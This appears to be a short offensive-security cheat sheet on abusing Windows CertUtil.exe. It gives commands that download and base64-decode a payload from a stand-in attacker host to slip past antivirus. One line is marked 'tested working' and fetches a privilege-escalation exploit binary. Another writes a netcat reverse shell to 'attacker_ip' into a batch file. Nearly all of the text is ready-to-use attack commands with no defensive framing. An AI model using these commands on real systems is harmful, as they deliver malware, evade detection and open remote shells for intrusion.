## Goals
CertUtil.exe Could Allow Attackers To Download Malware While Bypassing AV
* https://www.bleepingcomputer.com/news/security/certutilexe-could-allow-attackers-to-download-malware-while-bypassing-av/

## Sample usage - CertUtil.exe
To download a file using CertUtil.exe
* `certutil.exe -urlcache -split -f URL output.file`

To download an already base64-encoded file using CertUtil.exe (to avoid AV)
* How to encode a file first? cat then | base64?
* Download `certutil.exe -urlcache -split -f https://hackers.home/badcontent.txt bad.txt`
* Decode `certutil.exe -decode bad.txt bad.exe`
* Tested working: `certutil.exe -urlcache -split -f http://10.10.14.9/Chimichurri.exe C:\Windows\Temp\Chimichurri.exe`

## Sample usage - echo
* Write to simple file: `echo c:\Users\security\nc.exe -e cmd.exe attacker_ip 4444 > shell.bat`